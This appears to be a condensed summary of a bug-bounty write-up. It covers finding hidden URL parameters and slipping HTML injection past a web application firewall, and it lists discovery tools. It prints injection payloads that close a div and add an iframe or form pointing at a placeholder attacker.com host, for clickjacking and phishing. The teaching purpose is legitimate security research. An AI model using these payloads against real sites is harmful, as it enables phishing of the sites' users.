# Param Hunting to HTML Injection / XSS

**Source:** infosecwriteups.com — Dec 2022

Error params reflected in URL but WAF-protected from XSS. HTML injection via tag balancing (`</div>`) succeeded → iframe injection (clickjacking/phishing).

## Discovery Methodology

1. Login page returning error messages in URL: `?error=Invalid+credentials`
2. XSS payloads in error param — WAF blocked all JS payloads
3. Password reset page — no error param visible in normal flow
4. Manually added error param from login page:
   ```
   https://sub.redacted.com/reset?error=test
   ```
   Param reflected in page → unvalidated URL param processed by server

5. HTML tag balancing (XSS blocked by WAF):
   ```
   ?error=</div><iframe src="https://attacker.com">
   ```
   `</div>` closed existing container, `<iframe>` rendered → successful HTML injection

## Key Technique: Hidden Parameter Discovery

Params appearing only in specific flows can be manually injected into related endpoints:
1. Copy param names from one endpoint (login error: `?error=`)
2. Inject into related endpoints (password reset, registration)
3. Observe if param reflected or affects rendering

## Tools

- **Arjun** — hidden parameter discovery
- **xnLinkFinder** — passive discovery from JS (`pip3 install xnLinkFinder`)
- **ParamSpider** — mine params from web archives
- **Caido ParamFinder plugin**
- Manual: JS files, page source, error response patterns

## WAF Bypass via HTML Injection

When JS payloads blocked:
- `</div>` to close existing elements
- `<img src=x>` for content injection
- `<iframe>` for framing attacks
- `<form action="https://attacker.com">` for phishing
